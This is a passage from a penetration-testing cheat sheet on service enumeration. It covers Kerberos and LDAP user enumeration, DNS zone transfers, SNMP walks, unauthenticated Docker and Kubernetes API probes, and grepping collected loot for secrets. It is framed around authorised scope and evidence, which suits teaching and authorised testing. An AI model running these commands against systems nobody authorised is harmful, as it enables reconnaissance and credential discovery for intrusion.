> netexec ldap <DC-IP> -u '<USER>' -p '<PASSWORD>' --users --groups --pass-pol --trusted-for-delegation --admin-count
>
> # Kerberos user enumeration / password policy checks
> kerbrute userenum --dc <DC-IP> -d <DOMAIN> users.txt
> nmap -p 88 --script krb5-enum-users --script-args 'krb5-enum-users.realm=<DOMAIN>' <DC-IP>
>
> # DNS discovery for AD hosts and records
> dig @<DC-IP> _ldap._tcp.dc._msdcs.<DOMAIN> SRV
> dig @<DC-IP> _kerberos._tcp.<DOMAIN> SRV
> ```

> [!CHECK] AD follow-through
> - [ ] Identify the domain, DC hostname, DNS records, naming contexts, and password policy.
> - [ ] Inspect user descriptions, service accounts, SPNs, group membership, delegation, and readable SYSVOL/NETLOGON content.
> - [ ] If authorised credentials are found, validate them against expected services without uncontrolled spraying.
> - [ ] Treat LDAP signing/channel binding and NTLM relay requirements as separate configuration questions.

## 9. SSH, RDP, WinRM, VNC & Telnet

> [!EXAMPLE] Remote access enumeration
> ```bash
> # SSH algorithm/banner checks
> nmap -sV -p 22 --script ssh2-enum-algos,ssh-hostkey <IP>
> ssh -vvv <USER>@<IP>
>
> # Check private key format and permissions locally
> file id_rsa
> chmod 600 id_rsa
> ssh-keygen -y -f id_rsa
>
> # RDP service and NLA checks
> nmap -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info <IP>
> xfreerdp3 /v:<IP> /u:<USER> /p:'<PASSWORD>' /cert:ignore
>
> # WinRM
> nmap -sV -p 5985,5986 <IP>
> evil-winrm -i <IP> -u <USER> -p '<PASSWORD>'
>
> # VNC
> nmap -sV -p 5900-5905 --script vnc-info,vnc-title <IP>
> vncviewer <IP>:5900
>
> # Telnet: inspect banner; avoid sending secrets over cleartext
> nmap -sV -p 23 <IP>
> telnet <IP> 23
> ```

## 10. SMTP, DNS, SNMP & Mail Services

> [!EXAMPLE] More enumeration patterns
> ```bash
> # SMTP capabilities and TLS
> nmap -sV -p 25,465,587 --script smtp-commands,smtp-ntlm-info,smtp-open-relay <IP>
> openssl s_client -starttls smtp -connect <IP>:587 -crlf
>
> # DNS records and zone transfer
> dig @<DNS-IP> <DOMAIN> A
> dig @<DNS-IP> <DOMAIN> MX
> dig @<DNS-IP> <DOMAIN> TXT
> dig @<DNS-IP> <DOMAIN> ANY
> dig axfr @<DNS-IP> <DOMAIN>
>
> # SNMP system and process information
> snmpwalk -v2c -c public <IP> 1.3.6.1.2.1.1
> snmpwalk -v2c -c public <IP> 1.3.6.1.2.1.25.4.2.1.2
> snmpwalk -v2c -c public <IP> 1.3.6.1.4.1.77.1.2.25
>
> # POP3 / IMAP capability discovery
> nmap -sV -p 110,143,993,995 --script pop3-capabilities,imap-capabilities <IP>
> ```

## 11. Other Commonly Missed Services

> [!EXAMPLE] Service-specific probes
> ```bash
> # Telnet / alternate SSH / alternate web ports
> nmap -sV -p 23,2222,8000,8008,8080,8081,8443,8888 <IP>
>
> # VNC
> nmap -sV -p 5900-5910 --script vnc-info <IP>
>
> # MQTT (1883 plaintext, 8883 TLS)
> nmap -sV -p 1883,8883 <IP>
> mosquitto_sub -h <IP> -t '#' -v
>
> # Java RMI / registry
> nmap -sV -p 1099 --script rmi-dumpregistry <IP>
>
> # Docker / container API
> curl -sS http://<IP>:2375/version
> curl -sS http://<IP>:2375/containers/json?all=1
>
> # Kubernetes API / kubelet (where in scope)
> curl -k -i https://<IP>:6443/version
> curl -i http://<IP>:10250/healthz
>
> # RPC / NFS helper services
> rpcinfo -p <IP>
>
> # Java application / JMX ports are deployment-specific; scan all ports and fingerprint before testing.
> ```

## 12. Credential Hygiene, Loot Management & Evidence

> [!EXAMPLE] Keep output reproducible
> ```bash
> # Create a consistent per-target structure
> mkdir -p loot/<TARGET>/{scans,web,smb,ftp,nfs,ldap,creds,hashes,notes,evidence}
>
> # Record a command and preserve its output
> nmap -Pn -sC -sV -p <ports> <IP> -oA loot/<TARGET>/scans/services
>
> # Search downloaded material for likely secrets; inspect matches manually
> grep -RniE 'password|passwd|secret|token|api[_-]?key|private key|cpassword' loot/<TARGET>/ > loot/<TARGET>/notes/secret-hits.txt
>
> # Hash evidence files to preserve integrity
> find loot/<TARGET>/evidence -type f -print0 | sort -z | xargs -0 sha256sum > loot/<TARGET>/evidence/SHA256SUMS.txt
>
> # Safely unmount a mounted NFS export when finished
> sudo umount /mnt/nfs
> ```

> [!SUCCESS] Minimum evidence standard
> For each finding, retain: target and port, timestamp, command/request, relevant raw output or screenshot, observed condition, reproducible validation, practical impact, and remediation. Redact unrelated personal data and secrets from the final report; store raw evidence securely.

## 13. Decision Matrix — What to Do With a Finding

| Observation | Next validation step | Avoid this assumption |
|---|---|---|
| Anonymous or guest access | Enumerate actual readable/writable resources and sensitivity | “Login succeeded” means critical impact |
| Service banner matches a CVE | Confirm exact version/build, configuration, and affected component | Banner alone proves vulnerability |
| SMB signing disabled | Check relay prerequisites and target-side protections | Signing disabled automatically means exploitable |
| Web directory returns 200 | Compare body/size and confirm real content | Every 200 is a valid resource |
| Database accepts a connection | Enumerate identity, grants, and reachable schemas | Network reachability means data access or RCE |
| Redis/Docker/Elasticsearch responds unauthenticated | Determine exposed operations and impact with a read-only first check | Every exposed endpoint allows host takeover |
| LDAP reveals user records | Check permitted attributes and policy; minimise data collection | User enumeration alone is critical severity |
| NFS export is visible | Verify export permissions and effective access | `showmount` output proves writable access |
| SNMP community works | Identify exposed OIDs and sensitive data | `public` always exposes privileged data |

## 14. Final Service Enumeration Checklist

- [ ] All live hosts identified and tracked.
- [ ] Full TCP scan completed; relevant UDP scan completed.
- [ ] Service/version scans performed against discovered ports.
- [ ] All outputs saved in normal, grepable, XML, or `-oA` format as appropriate.
- [ ] Hostnames, virtual hosts, TLS certificates, and redirects recorded.
- [ ] Anonymous/default access checked where applicable.
- [ ] Shares, exports, directories, APIs, database schemas, and identity data enumerated within scope.
- [ ] Potential credentials validated carefully and recorded with provenance.
- [ ] CVE hypotheses verified against actual build/configuration.
- [ ] Findings prioritised by demonstrated impact, not tool severity alone.
- [ ] Temporary files, mounts, listeners, and test artefacts cleaned up.
- [ ] Report includes evidence, impact, remediation, and limitations.

> [!ABSTRACT] Field rule
> **A port is a starting point, not a finding.** Build a chain from exposure → reachable functionality → permission/configuration weakness → validated impact → defensible evidence. When a step is unproven, record it as an enumeration lead rather than claiming exploitation.
